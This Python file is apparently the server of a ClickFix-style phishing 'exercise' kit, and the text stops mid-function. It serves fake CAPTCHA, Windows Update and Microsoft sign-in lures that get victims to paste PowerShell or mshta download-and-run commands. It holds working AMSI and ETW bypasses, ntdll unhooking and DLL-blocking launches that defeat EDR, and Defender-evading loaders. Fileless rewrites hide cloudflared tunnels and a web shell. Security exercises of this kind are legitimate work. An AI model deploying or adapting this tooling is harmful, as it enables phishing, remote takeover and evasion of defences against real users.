"""Facilitator dashboard and API for the nginx beacon log."""
import base64
import csv
from datetime import datetime
import gzip
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from io import StringIO
import json
import os
from pathlib import Path
import random
import re
import string
import subprocess
import threading
from urllib.parse import parse_qs, urlsplit

ROOT = Path(os.getenv('TTX_ROOT', '/var/www/html/ttx'))
SOURCE = Path(os.getenv('TTX_SOURCE', '/opt/ttx/rmm'))
ACCESS_LOG = Path(os.getenv('TTX_ACCESS_LOG', '/var/log/nginx/ttx-access.log'))
PAGE = Path(__file__).with_name('index.html')
THEME = Path(__file__).with_name('theme.css')
MASCOT = Path(__file__).with_name('mascot.png')
FAVICON = Path(__file__).with_name('favicon.png')
LURES = ROOT / 'lures'
REQUEST = re.compile(r'\[([^]]+)\] "GET ([^ ]+) HTTP/[^"]+" (\d+)')

# Lure template metadata — each maps to a file under ttx/lures/
LURE_TEMPLATES = {
    'captcha': {
        'name': 'Streaming CAPTCHA',
        'description': 'Fake video streaming site with a human-verification popup',
        'file': 'captcha.html',
    },
    'update': {
        'name': 'Windows Update',
        'description': 'Fake Windows Update screen requiring manual verification to install a security patch',
        'file': 'update.html',
    },
    'mfa': {
        'name': 'MFA Security Alert',
        'description': 'Fake Microsoft sign-in page with an identity verification prompt triggered by suspicious activity',
        'file': 'mfa.html',
    },
}

_lure_template = 'captcha'

# Serialise tool switches so two overlapping POSTs can't corrupt the served copy
_switch_lock = threading.Lock()

# Difficulty mode: 'normal', 'hard' (comments stripped), 'extra-hard' (obfuscated)
_difficulty = 'normal'

# Granular evasion toggles (each independently on/off)
_evasion_flags = {
    'amsi': False,     # AMSI bypass (patches AmsiScanBuffer)
    'etw': False,      # ETW patch (disables tracing)
    'cradle': False,   # Obfuscate clipboard cradle (break IEX/WebClient regex)
    'strings': False,  # String-break cmdlet names in .ps1 scripts
}

# Weaponization toggles (change runtime execution, not just presentation)
_weapon_flags = {
    'unhook': False,     # Restore pristine ntdll.dll .text from disk (strip EDR hooks)
    'mitigation': False, # Block non-Microsoft DLL loads (ProcessSignaturePolicy)
    'lolbin': False,     # Serve stage1 as HTA; clipboard command becomes mshta
    'defender': False,   # JScript loader: bypass Defender ClickFix detection
    'fileless': False,   # Cloudflared: temp-path binary + in-memory scripts, no disk artifacts
}

# Legacy level accessor for backward compat (read-only summary)
def _evasion_level():
    f = _evasion_flags
    if not any(f.values()):
        return 'off'
    if f['amsi'] and f['etw'] and f['cradle'] and f['strings']:
        return 'full'
    if f['amsi'] and not f['etw'] and not f['cradle'] and not f['strings']:
        return 'standard'
    return 'custom'


def _strip_ps1_comments(text):
    """Remove PowerShell comments (full-line and block) from script text.

    Preserves content inside here-strings (@'...'@ and @"..."@) where
    characters like # are literal data, not comment markers.
    """
    text = re.sub(r'<#.*?#>', '', text, flags=re.DOTALL)
    lines = []
    in_here_string = False
    here_close = None
    for line in text.splitlines():
        stripped = line.strip()
        if in_here_string:
            lines.append(line)
            if stripped == here_close:
                in_here_string = False
            continue
        if stripped.endswith("@'") or stripped == "@'":
            in_here_string = True
            here_close = "'@"
            lines.append(line)
            continue
        if stripped.endswith('@"') or stripped == '@"':
            in_here_string = True
            here_close = '"@'
            lines.append(line)
            continue
        if stripped.startswith('#'):
            continue
        if not stripped:
            continue
        lines.append(line)
    return '\n'.join(lines) + '\n' if lines else ''


def _ps1_files():
    """Return all .ps1 files under ROOT, excluding the generated stage0 loader."""
    return [p for p in ROOT.glob('**/*.ps1') if p.name != 'stage0.ps1']


def _apply_hard_mode():
    """Strip comments from all served .ps1 files, backing up originals."""
    for ps1 in _ps1_files():
        orig = ps1.with_suffix('.ps1.orig')
        if not orig.exists():
            orig.write_text(ps1.read_text())
        stripped = _strip_ps1_comments(orig.read_text())
        ps1.write_text(stripped)


def _revert_hard_mode():
    """Restore original .ps1 files from backups."""
    for ps1 in _ps1_files():
        orig = ps1.with_suffix('.ps1.orig')
        if orig.exists():
            ps1.write_text(orig.read_text())
            orig.unlink()


def _rand_var():
    return ''.join(random.choices(string.ascii_lowercase, k=random.randint(2, 5)))


def _obfuscate_ps1(text):
    """Compress, base64-encode, and wrap in an obfuscated GZip+IEX decoder."""
    stripped = _strip_ps1_comments(text)
    compressed = gzip.compress(stripped.encode('utf-8'))
    encoded = base64.b64encode(compressed).decode('ascii')

    # Pick three unique random variable names
    names = set()
    while len(names) < 3:
        names.add(_rand_var())
    v = list(names)

    # Split the base64 string into random chunks to hinder quick copying
    chunks, i = [], 0
    while i < len(encoded):
        size = random.randint(40, 80)
        chunks.append(encoded[i:i + size])
        i += size

    lines = [f"${v[0]}=''"]
    for c in chunks:
        lines.append(f"${v[0]}+='{c}'")

    lines += [
        f"${v[1]}=[Convert]::FromBase64String(${v[0]})",
        f"${v[2]}=New-Object IO.MemoryStream(,${v[1]})",
        f"${v[1]}=New-Object IO.Compression.GZipStream(${v[2]},"
        "[IO.Compression.CompressionMode]::Decompress)",
        f"${v[2]}=New-Object IO.StreamReader(${v[1]})",
        f"Invoke-Expression ${v[2]}.ReadToEnd()",
    ]
    return '\n'.join(lines) + '\n'


# ── Evasion constants & transforms ────────────────────────────────────────
_AMSI_BYPASS = (
    "try{$t=[Ref].Assembly.GetType(('System.Management.Automation.'"
    "+[char]65+'msi'+[char]85+'tils'));"
    "$f=$t.GetField(([char]97+'msiInit'+[char]70+'ailed'),"
    "'NonPublic,Static');$f.SetValue($null,$true)}catch{}\n"
)

_ETW_PATCH = (
    "try{[Reflection.Assembly]::LoadWithPartialName('System.Core')|Out-Null;"
    "$p=[Ref].Assembly.GetType('System.Management.Automation.Tracing."
    "PSEtwLogProvider').GetField('etwProvider','NonPublic,Static')"
    ".GetValue($null);[System.Diagnostics.Eventing.EventProvider]"
    ".GetField('m_enabled','NonPublic,Instance').SetValue($p,0)}catch{}\n"
)

_MASQ_DIR = '$env:LOCALAPPDATA\\Microsoft\\WindowsServices'

# ── Weaponization constants & transforms ─────────────────────────────────
# These toggles change runtime execution on participant machines, not just
# how the served scripts read. They aim at EDR user-mode telemetry.

# ntdll unhooking: copy the pristine .text section of ntdll.dll from disk over
# the loaded module, stripping EDR user-mode inline hooks (CrowdStrike,
# SentinelOne, etc. hook ntdll exports for syscall telemetry). Runs in every
# PowerShell stage that carries the header. Stock PowerShell 5.1 compatible.
_UNHOOK_ROUTINE = r'''function Restore-Ntdll {
  try {
    if (-not ('NtdllPatch' -as [type])) {
      Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class NtdllPatch {
  [DllImport("kernel32.dll", SetLastError = true)]
  public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
  public static bool Unprotect(IntPtr addr, int size) {
    uint old;
    return VirtualProtect(addr, (UIntPtr)(uint)size, 0x40, out old);
  }
  public static bool Reprotect(IntPtr addr, int size) {
    uint old;
    return VirtualProtect(addr, (UIntPtr)(uint)size, 0x20, out old);
  }
}
'@
    }
    $proc = [System.Diagnostics.Process]::GetCurrentProcess()
    $mod = $proc.Modules | Where-Object { $_.ModuleName -eq 'ntdll.dll' } | Select-Object -First 1
    if (-not $mod) { return }
    $base = $mod.BaseAddress
    $disk = [IO.File]::ReadAllBytes("$env:SystemRoot\System32\ntdll.dll")
    $e_lfanew = [Runtime.InteropServices.Marshal]::ReadInt32($base, 0x3C)
    $numSec = [Runtime.InteropServices.Marshal]::ReadInt16($base, $e_lfanew + 6)
    $optSize = [Runtime.InteropServices.Marshal]::ReadInt16($base, $e_lfanew + 20)
    $secOff = $e_lfanew + 24 + $optSize
    for ($i = 0; $i -lt $numSec; $i++) {
      $off = $secOff + ($i * 40)
      $nb = New-Object byte[] 8
      [Runtime.InteropServices.Marshal]::Copy([IntPtr]::Add($base, $off), $nb, 0, 8)
      if ([Text.Encoding]::ASCII.GetString($nb).Trim([char]0) -ne '.text') { continue }
      $vsize = [Runtime.InteropServices.Marshal]::ReadInt32($base, $off + 8)
      $vaddr = [Runtime.InteropServices.Marshal]::ReadInt32($base, $off + 12)
      $d_lfanew = [BitConverter]::ToInt32($disk, 0x3C)
      $d_numSec = [BitConverter]::ToInt16($disk, $d_lfanew + 6)
      $d_optSize = [BitConverter]::ToInt16($disk, $d_lfanew + 20)
      $d_secOff = $d_lfanew + 24 + $d_optSize
      for ($j = 0; $j -lt $d_numSec; $j++) {
        $doff = $d_secOff + ($j * 40)
        if ([Text.Encoding]::ASCII.GetString($disk, $doff, 8).Trim([char]0) -ne '.text') { continue }
        $dsize = [BitConverter]::ToInt32($disk, $doff + 8)
        $draw = [BitConverter]::ToInt32($disk, $doff + 20)
        $n = [Math]::Min($vsize, $dsize)
        if ($n -le 0) { return }
        $target = [IntPtr]::Add($base, $vaddr)
        $clean = New-Object byte[] $n
        [Array]::Copy($disk, $draw, $clean, 0, $n)
        if ([NtdllPatch]::Unprotect($target, $n)) {
          [Runtime.InteropServices.Marshal]::Copy($clean, 0, $target, $n)
          [NtdllPatch]::Reprotect($target, $n) | Out-Null
        }
        return
      }
    }
  } catch {}
}
Restore-Ntdll
'''

# Mitigation policy launch: create hidden PowerShell children with
# PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY / BLOCK_NON_MICROSOFT_BINARIES so
# EDR sensor DLLs cannot inject into them. Falls back to a plain hidden
# Start-Process if the policy launch fails.
_MITIGATION_ROUTINE = r'''function Start-ProtectedProcess {
  param([string]$Exe, [string]$Arguments)
  try {
    if (-not ('ProtectedLaunch' -as [type])) {
      Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class ProtectedLaunch {
  [StructLayout(LayoutKind.Sequential)]
  struct STARTUPINFO {
    public int cb;
    public IntPtr lpReserved, lpDesktop, lpTitle;
    public int lpX, lpY, lpXSize, lpYSize, lpXCountChars, lpYCountChars, lpFillAttribute, dwFlags;
    public short wShowWindow, cbReserved2;
    public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
  }
  [StructLayout(LayoutKind.Sequential)]
  struct STARTUPINFOEX {
    public STARTUPINFO si;
    public IntPtr lpAttributeList;
  }
  [StructLayout(LayoutKind.Sequential)]
  struct PROCESS_INFORMATION {
    public IntPtr hProcess, hThread;
    public int dwProcessId, dwThreadId;
  }
  [StructLayout(LayoutKind.Sequential)]
  struct SECURITY_ATTRIBUTES {
    public int nLength;
    public IntPtr lpSecurityDescriptor, bInheritHandle;
  }
  [DllImport("kernel32.dll", SetLastError = true)]
  static extern bool InitializeProcThreadAttributeList(IntPtr list, int count, int flags, ref IntPtr size);
  [DllImport("kernel32.dll", SetLastError = true)]
  static extern bool UpdateProcThreadAttribute(IntPtr list, uint flags, IntPtr attribute, ref long value, IntPtr size, IntPtr prev, IntPtr retSize);
  [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
  static extern bool CreateProcess(IntPtr app, IntPtr cmd, ref SECURITY_ATTRIBUTES pa, ref SECURITY_ATTRIBUTES ta, bool inherit, uint flags, IntPtr env, string cwd, ref STARTUPINFOEX si, out PROCESS_INFORMATION pi);
  [DllImport("kernel32.dll", SetLastError = true)]
  static extern void DeleteProcThreadAttributeList(IntPtr list);
  [DllImport("kernel32.dll", SetLastError = true)]
  static extern bool CloseHandle(IntPtr handle);
  public static int Start(string exe, string args) {
    long policy = 0x100000000000; // BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON
    IntPtr size = IntPtr.Zero;
    InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref size);
    IntPtr list = Marshal.AllocHGlobal(size);
    IntPtr cmd = Marshal.StringToHGlobalUni(exe + " " + args);
    try {
      if (!InitializeProcThreadAttributeList(list, 1, 0, ref size)) return -1;
      if (!UpdateProcThreadAttribute(list, 0, (IntPtr)0x20007, ref policy, (IntPtr)8, IntPtr.Zero, IntPtr.Zero)) return -1;
      STARTUPINFOEX si = new STARTUPINFOEX();
      si.si.cb = Marshal.SizeOf(typeof(STARTUPINFOEX));
      si.lpAttributeList = list;
      SECURITY_ATTRIBUTES sa = new SECURITY_ATTRIBUTES();
      sa.nLength = Marshal.SizeOf(typeof(SECURITY_ATTRIBUTES));
      PROCESS_INFORMATION pi;
      if (!CreateProcess(IntPtr.Zero, cmd, ref sa, ref sa, false, 0x08080000, IntPtr.Zero, null, ref si, out pi)) return -1;
      CloseHandle(pi.hProcess);
      CloseHandle(pi.hThread);
      return pi.dwProcessId;
    } finally {
      DeleteProcThreadAttributeList(list);
      Marshal.FreeHGlobal(list);
      Marshal.FreeHGlobal(cmd);
    }
  }
}
'@
    }
    [ProtectedLaunch]::Start($Exe, $Arguments) | Out-Null
  } catch {
    Start-Process $Exe -ArgumentList $Arguments -WindowStyle Hidden
  }
}
'''


def _evasion_header():
    """Return the evasion pre-execution header (never obfuscated)."""
    f = _evasion_flags
    if not f['amsi'] and not f['etw']:
        return ''
    parts = []
    if f['etw']:
        parts.append('Start-Sleep -Seconds (Get-Random -Minimum 30 -Maximum 120)')
    parts.append(_AMSI_BYPASS.rstrip('\n'))
    parts.append('[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12')
    if f['etw']:
        parts.append(_ETW_PATCH.rstrip('\n'))
    if f['amsi'] or f['etw']:
        parts.append(
            f'$_evDir="{_MASQ_DIR}";'
            'if(-not(Test-Path $_evDir))'
            '{New-Item -ItemType Directory -Path $_evDir -Force|Out-Null}'
        )
    return '\n'.join(parts) + '\n'


def _evasion_body_transforms(text):
    """Apply evasion body transforms that get obfuscated alongside the script."""
    f = _evasion_flags
    if not any(f.values()):
        return text
    if f['amsi'] or f['etw']:
        # Use variable-based method invocation so _string_break_ps1 can
        # safely replace Net.WebClient without breaking the .DownloadFile call.
        # The method name is already split via format-operator; string_break
        # won't match 'DownloadFile' because it's split across the -f args.
        text = re.sub(
            r'Invoke-WebRequest\s+-Uri\s+(\$\w+)\s+-OutFile\s+(\$\w+)\s+-UseBasicParsing',
            r"$_wc=New-Object Net.WebClient;$_df=('{0}{1}'-f'Download','File');$_wc.$_df(\1,\2)",
            text,
        )
        text = re.sub(
            r'(\$File\s*=\s*")\$env:PUBLIC\\([^"]*)"',
            lambda m: f'{m.group(1)}$_evDir\\{m.group(2)}"',
            text,
        )
        text = text.replace('-ExecutionPolicy Bypass', '-ep Bypass')
    if f['strings']:
        text = _string_break_ps1(text)
    return text


def _string_break_ps1(text):
    """Break well-known cmdlet names via format-string operator to defeat static signatures.

    Uses PowerShell's -f operator instead of '+' concatenation so the result
    does not match generic obfuscation detectors that flag ('x'+'y') patterns.
    """
    replacements = [
        ('Invoke-WebRequest', "& ('{0}{1}'-f'Invoke-Web','Request')"),
        ('Invoke-RestMethod', "& ('{0}{1}'-f'Invoke-Rest','Method')"),
        ('DownloadString', "('{0}{1}'-f'Download','String')"),
        ('DownloadFile', "('{0}{1}'-f'Download','File')"),
        ('Start-Process', "& ('{0}{1}'-f'Start-Proc','ess')"),
        ('Invoke-Expression', "& ('{0}{1}'-f'Invoke-Exp','ression')"),
        ('Net.WebClient', "('{0}{1}'-f'Net.Web','Client')"),
    ]
    for original, replacement in replacements:
        text = text.replace(original, replacement)
    return text


_CRADLE_RE = re.compile(r'let PAYLOAD_COMMAND = `[^`]+`;')
_ATTACK_MODE_RE = re.compile(r"let ATTACK_MODE = '[^']+';")
_STAGE1_URL_RE = re.compile(r"""(https?://[^\s"']+/ttx/stage1\.ps1)""")

# The participant page explicitly instructs users to paste into the Windows
# Run dialog. Run's edit control is not a general-purpose shell command line;
# keep a conservative, testable budget instead of assuming cmd.exe semantics.
RUN_DIALOG_COMMAND_LIMIT = 259


def _launch_diagnostics(payload_command):
    """Describe the supported paste target and length budget for a clipboard value.

    PowerShell and Command Prompt are deliberately not claimed as supported
    targets: each adds another parser with different quoting and expansion
    rules. This check catches the Run dialog's practical length constraint;
    Windows integration tests remain responsible for end-to-end validation.
    """
    length = len(payload_command)
    within_budget = length <= RUN_DIALOG_COMMAND_LIMIT
    if within_budget:
        message = (
            f'Windows Run command is {length}/{RUN_DIALOG_COMMAND_LIMIT} characters; '
            'end-to-end Windows validation is still required.'
        )
    else:
        message = (
            f'Windows Run command is {length}/{RUN_DIALOG_COMMAND_LIMIT} characters '
            'and may be truncated. This configuration is not Run-compatible.'
        )
    return {
        'target': 'windows-run',
        'command_length': length,
        'command_limit': RUN_DIALOG_COMMAND_LIMIT,
        'within_budget': within_budget,
        'validated': False,
        'message': message,
        'unsupported_targets': ['cmd', 'windows-powershell', 'powershell-7'],
    }


def _current_launch_diagnostics():
    """Return launch metadata for the clipboard command currently being served."""
    index = ROOT / 'index.html'
    fallback = {
        'target': 'windows-run',
        'command_length': 0,
        'command_limit': RUN_DIALOG_COMMAND_LIMIT,
        'within_budget': False,
        'validated': False,
        'unsupported_targets': ['cmd', 'windows-powershell', 'powershell-7'],
    }
    if not index.exists():
        return {
            **fallback,
            'message': 'Participant page is unavailable; launch compatibility is unknown.',
        }
    match = _CRADLE_RE.search(index.read_text())
    if not match:
        return {
            **fallback,
            'message': 'Clipboard command was not found; launch compatibility is unknown.',
        }
    payload_command = match.group().split('`', 2)[1]
    return _launch_diagnostics(payload_command)


def _apply_cradle_evasion():
    """Rewrite the clipboard cradle in the participant page for the current evasion flags.

    Evasion techniques are served in a separate stage0.ps1 loader instead of
    being inlined in the clipboard command.  This keeps the pasted command
    within the Windows Run dialog character limit while preserving all evasion
    options.  The loader runs AMSI/ETW bypasses *before* downloading stage1.ps1
    so AMSI never scans the main payload.
    """
    index = ROOT / 'index.html'
    if not index.exists():
        return
    html = index.read_text()
    m = _CRADLE_RE.search(html)
    if not m:
        return
    url = _current_stage1_url(m.group())
    if not url:
        return

    needs_stage0 = (
        _evasion_flags['amsi']
        or _evasion_flags['etw']
        or _evasion_flags['cradle']
    )

    if needs_stage0:
        (ROOT / 'stage0.ps1').write_text(_generate_stage0(url))
    else:
        _remove_stage0()

    if _weapon_flags['defender']:
        _remove_loader_js()
        _remove_run_cmd()
        _remove_stage1_hta()
        if needs_stage0:
            # Inline stage0 content directly into the encoded command.
            # A two-stage download (encoded cmd → stage0 → stage1) fails
            # because AMSI scans stage0 and blocks the bypass code before
            # it can execute.  Inlining runs everything in one script block
            # under -EncodedCommand, and Terminal has no character limit.
            cmd = _generate_stage0(url).rstrip('\n')
            _remove_stage0()
        else:
            cmd = f'iex(iwr {url})'
        enc = base64.b64encode(cmd.encode('utf-16-le')).decode()
        new_line = f'let PAYLOAD_COMMAND = `powershell -w 1 -e {enc}`;'
    elif _weapon_flags['lolbin']:
        _remove_loader_js()
        _remove_run_cmd()
        _write_stage1_hta(url, needs_stage0)
        hta_url = url.replace('stage1.ps1', 'stage1.hta')
        new_line = f'let PAYLOAD_COMMAND = `mshta {hta_url}`;'
    else:
        _remove_loader_js()
        _remove_run_cmd()
        _remove_stage1_hta()
        if needs_stage0:
            stage0_url = url.replace('stage1.ps1', 'stage0.ps1')
            new_line = (
                'let PAYLOAD_COMMAND = '
                f'`powershell -w hidden -c "iwr {stage0_url} -useb | iex"`;'
            )
        else:
            new_line = (
                'let PAYLOAD_COMMAND = '
                f'`powershell -w hidden -c "iwr {url} -useb | iex"`;'
            )
    html = html[:m.start()] + new_line + html[m.end():]
    mode = 'termfix' if _weapon_flags['defender'] else 'clickfix'
    mode_line = f"let ATTACK_MODE = '{mode}';"
    html = _ATTACK_MODE_RE.sub(mode_line, html)
    index.write_text(html)
    launch = _launch_diagnostics(new_line.split('`', 2)[1])
    print(f"[launch] {launch['message']}", flush=True)


def _obfuscate_cradle_download(url):
    """Build an obfuscated download expression that evades IEX+WebClient regex patterns.

    Uses -f format operator and variable-based method invocation instead of
    string concatenation to avoid generic obfuscation detectors.
    """
    return (
        "$c=('{0}{1}'-f'Net.Web','Client');"
        "$w=New-Object $c;"
        "$m=('{0}{1}'-f'Download','String');"
        f"$w.$m('{url}')"
    )


def _obfuscate_cradle_execute(download_expr):
    """Wrap a download expression in an obfuscated execution sink.

    Uses Invoke-Expression via format-operator alias to avoid literal
    IEX or Invoke-Expression appearing next to the download pattern.
    The download expression contains semicolons between statements,
    so it must be wrapped in $() to form a valid subexpression.
    """
    return f"& ('{'{'}0{'}'}{{1}}'-f'Invoke-Exp','ression') $({download_expr})"


def _generate_stage0(stage1_url):
    """Generate a small loader script that sets up evasion then downloads stage1.

    By running the AMSI/ETW bypasses in a separate loader that is downloaded
    and IEX'd first, the bypasses execute *before* AMSI scans stage1.ps1.
    This keeps the clipboard cradle short enough for the Windows Run dialog
    while preserving all evasion techniques.
    """
    f = _evasion_flags
    parts = []
    parts.append(
        '[Net.ServicePointManager]::SecurityProtocol='
        '[Net.SecurityProtocolType]::Tls12'
    )
    if f['amsi']:
        parts.append(_AMSI_BYPASS.rstrip('\n'))
    if f['etw']:
        parts.append(
            'Start-Sleep -Seconds (Get-Random -Minimum 30 -Maximum 120)'
        )
        parts.append(_ETW_PATCH.rstrip('\n'))
    if f['cradle']:
        download = _obfuscate_cradle_download(stage1_url)
        execute = _obfuscate_cradle_execute(download)
        parts.append(execute)
    else:
        parts.append(
            f"IEX((New-Object Net.WebClient).DownloadString('{stage1_url}'))"
        )
    return '\n'.join(parts) + '\n'


def _remove_stage0():
    """Remove stage0.ps1 and any stale .orig backup."""
    for suffix in ('.ps1', '.ps1.orig'):
        p = ROOT / ('stage0' + suffix)
        if p.exists():
            p.unlink()


def _generate_loader_js(download_url):
    """Generate a JScript loader that downloads and executes PowerShell via env var.

    Uses MSXML2.XMLHTTP to download the payload and stores it in a process
    environment variable, avoiding disk writes that trigger Defender's
    Fleisnam.E file scanner.  The initial curl + cscript delivery bypasses
    Defender's ClickFix.ABA command-line pattern matching.
    """
    return (
        'var x=new ActiveXObject("MSXML2.XMLHTTP");\n'
        f'x.open("GET","{download_url}",false);\n'
        'x.send();\n'
        'var sh=new ActiveXObject("WScript.Shell");\n'
        'var env=sh.Environment("Process");\n'
        'env.Item("P")=x.responseText;\n'
        'sh.Run("powershell -w 1 -ep bypass -c iex($env:P)",0);\n'
    )


def _remove_loader_js():
    """Remove the served loader.js when Defender evasion is off."""
    p = ROOT / 'loader.js'
    if p.exists():
        p.unlink()


def _generate_run_cmd(download_url):
    """Generate a batch file that downloads and runs the payload via PowerShell.

    The clipboard command downloads this .cmd file and runs it.  This breaks
    the download+execute pattern that Defender's ClickFix.ABA detects in the
    initial cmd.exe command line — the .cmd file is a plain batch script,
    and the PowerShell invocation happens in a child process one level
    removed from the Run dialog.
    """
    return (
        '@echo off\r\n'
        f'powershell -w 1 -ep bypass -c "iex(iwr \'{download_url}\' -useb)"\r\n'
        'del %~f0\r\n'
    )


def _remove_run_cmd():
    """Remove the served run.cmd when Defender evasion is off."""
    p = ROOT / 'run.cmd'
    if p.exists():
        p.unlink()


# ── Weaponization helpers ────────────────────────────────────────────────
_PARAM_LEAD_RE = re.compile(
    r'\A(?:\s|#[^\n]*\n|<#.*?#>)*param\s*\(', re.DOTALL | re.IGNORECASE,
)


def _find_param_end(source):
    """Return the index just past a leading param() block, or 0 if there is none.

    PowerShell only binds script parameters when param() is the first
    statement, so prepended headers must be inserted *after* it.
    """
    lead = _PARAM_LEAD_RE.match(source)
    if not lead:
        return 0
    i = lead.end() - 1  # index of the '(' that opens the param block
    depth = 0
    quote = None
    while i < len(source):
        c = source[i]
        if quote:
            if c == quote:
                nxt = source[i + 1] if i + 1 < len(source) else ''
                if nxt == quote:      # escaped quote ('' or "")
                    i += 1
                else:
                    quote = None
            elif c == '`' and quote == '"':
                i += 1                # backtick escape in a double-quoted string
        elif c in ('"', "'"):
            quote = c
        elif c == '(':
            depth += 1
        elif c == ')':
            depth -= 1
            if depth == 0:
                return i + 1
        i += 1
    return 0


def _insert_header(source, header):
    """Insert *header* after any leading param() block (or at the top)."""
    if not header:
        return source
    end = _find_param_end(source)
    if end:
        return source[:end] + '\n' + header + source[end:]
    return header + source


def _weapon_header():
    """Return the weaponization pre-execution header (never obfuscated)."""
    f = _weapon_flags
    parts = []
    if f['unhook']:
        parts.append(_UNHOOK_ROUTINE.rstrip('\n'))
    if f['mitigation']:
        parts.append(_MITIGATION_ROUTINE.rstrip('\n'))
    return '\n'.join(parts) + '\n' if parts else ''


def _weapon_body_transforms(text):
    """Rewrite PowerShell child launches to use the protected launcher."""
    if not _weapon_flags['mitigation']:
        return text
    # stage1.ps1 form: Start-Process 'powershell.exe' -WindowStyle Hidden -ArgumentList "..."
    text = re.sub(
        r"Start-Process\s+'powershell\.exe'\s+-WindowStyle\s+Hidden\s+-ArgumentList\s+(.+)$",
        r"Start-ProtectedProcess 'powershell.exe' \1",
        text, flags=re.MULTILINE,
    )
    # install.ps1 form: Start-Process powershell.exe -ArgumentList $BArgs -WindowStyle Hidden
    text = re.sub(
        r'Start-Process\s+powershell\.exe\s+-ArgumentList\s+(\$\w+)\s+-WindowStyle\s+Hidden',
        r"Start-ProtectedProcess 'powershell.exe' \1",
        text,
    )
    text = text.replace('-ExecutionPolicy Bypass', '-ep Bypass')
    return text


def _fileless_cloudflared_transform(text, filepath):
    """Rewrite scripts to minimize disk artifacts when fileless mode is on.

    Handles three layers of the attack chain:
    - stage1.ps1: loader drops to temp path instead of %PUBLIC%, skips persistence
    - rmm.ps1: activity log and install script go to temp paths, cleaned up after use
    - cloudflared install.ps1: binary and tunnel log go to temp paths, web shell
      keeps HTML and listener entirely in memory
    """
    if not _weapon_flags['fileless']:
        return text
    name = filepath.name if hasattr(filepath, 'name') else str(filepath)
    parent = str(filepath.parent.name) if hasattr(filepath, 'parent') else ''

    # ── stage1.ps1: loader that downloads rmm.ps1 ─────────────────────
    if name == 'stage1.ps1':
        # Drop rmm.ps1 to a random temp path instead of %PUBLIC%\WindowsVerification.ps1
        text = text.replace(
            "$PayloadPath = \"$env:PUBLIC\\WindowsVerification.ps1\"",
            "$PayloadPath = Join-Path $env:TEMP ([System.IO.Path]::GetRandomFileName() + '.tmp')",
        )
        # Skip scheduled-task persistence entirely
        text = re.sub(
            r"Beacon 'persist'\n.*?Beacon 'done'",
            "Beacon 'done'",
            text, flags=re.DOTALL,
        )
        # Delete the dropped payload after the child process starts
        text = text.replace(
            "Beacon 'first-exec'\n",
            "Beacon 'first-exec'\n"
        )
        # Add cleanup after Start-Process launches the child
        text = re.sub(
            r"(Start-Process 'powershell\.exe' -WindowStyle Hidden -ArgumentList .+)\n",
            r"\1\n"
            "Start-Sleep -Seconds 2; Remove-Item $PayloadPath -ErrorAction SilentlyContinue\n",
            text,
        )
        return text

    # ── rmm.ps1: tool-agnostic loader that downloads install.ps1 ──────
    if name == 'rmm.ps1':
        # Activity log to a random temp path instead of %PUBLIC%\WindowsVerification.log
        text = text.replace(
            '$Log = "$env:PUBLIC\\WindowsVerification.log"',
            "$Log = Join-Path $env:TEMP ([System.IO.Path]::GetRandomFileName() + '.log')",
        )
        # Install script to a random temp path instead of %PUBLIC%\rmm-<tool>.ps1
        text = text.replace(
            '$InstallPath = "$env:PUBLIC\\rmm-$Tool.ps1"',
            "$InstallPath = Join-Path $env:TEMP ([System.IO.Path]::GetRandomFileName() + '.tmp')",
        )
        # Delete the install script and log after dot-sourcing completes
        text = text.replace(
            '. $InstallPath',
            ". $InstallPath\n"
            "Remove-Item $InstallPath -ErrorAction SilentlyContinue\n"
            "Remove-Item $Log -ErrorAction SilentlyContinue",
        )
        return text

    # ── cloudflared install.ps1 scripts ───────────────────────────────
    if 'cloudflared' not in parent:
        return text

    # Binary: random temp path instead of %PUBLIC%
    text = text.replace(
        '$File  = "$env:PUBLIC\\cloudflared.exe"',
        "$File  = Join-Path $env:TEMP ([System.IO.Path]::GetRandomFileName() + '.tmp')",
    )

    # Tunnel log: random temp path instead of %PUBLIC%
    text = text.replace(
        '$LogFile = "$env:PUBLIC\\cloudflared-tunnel.log"',
        "$LogFile = Join-Path $env:TEMP ([System.IO.Path]::GetRandomFileName() + '.log')",
    )

    # Capture PID with -PassThru so the polling loop can check by ID
    # (the renamed binary means Get-Process -Name 'cloudflared' won't find it)
    text = text.replace(
        'Start-Process $File -ArgumentList',
        '$proc = Start-Process $File -ArgumentList',
    )
    text = text.replace(
        '-RedirectStandardError $LogFile',
        '-RedirectStandardError $LogFile -PassThru',
    )

    # Replace name-based process check with PID-based check in polling loop
    text = text.replace(
        "Get-Process -Name $Check -ErrorAction SilentlyContinue",
        "Get-Process -Id $proc.Id -ErrorAction SilentlyContinue",
    )

    # Delete binary after process starts (the running process keeps it mapped)
    text = text.replace(
        "Add-Content $Log \"$(Get-Date -f s)  launched $Desc\"",
        "Add-Content $Log \"$(Get-Date -f s)  launched $Desc\"\n"
        "Start-Sleep -Seconds 2; Remove-Item $File -ErrorAction SilentlyContinue",
    )

    # Delete tunnel log after URL is scraped
    text = text.replace(
        "if ($TunnelUrl) {",
        "Remove-Item $LogFile -ErrorAction SilentlyContinue\nif ($TunnelUrl) {",
    )

    # Web shell: in-memory listener instead of disk files
    if 'webshell' in parent:
        # Don't write HTML to disk
        text = text.replace(
            'Set-Content -Path $HtmlPath -Value $HtmlContent -Encoding UTF8\n'
            'Add-Content $Log "$(Get-Date -f s)  wrote web shell page"',
            'Add-Content $Log "$(Get-Date -f s)  web shell page kept in memory"',
        )

        # Listener reads HTML from env var instead of a file
        text = text.replace(
            "$html = [IO.File]::ReadAllText($htmlFile)",
            "$html = $env:_SHELL_HTML",
        )

        # Don't write listener script to disk
        text = text.replace(
            'Set-Content -Path $ShellPath -Value $ShellContent -Encoding UTF8\n'
            'Add-Content $Log "$(Get-Date -f s)  wrote web shell listener"',
            'Add-Content $Log "$(Get-Date -f s)  web shell listener kept in memory"',
        )

        # Set the HTML env var and launch via EncodedCommand instead of -File
        text = text.replace(
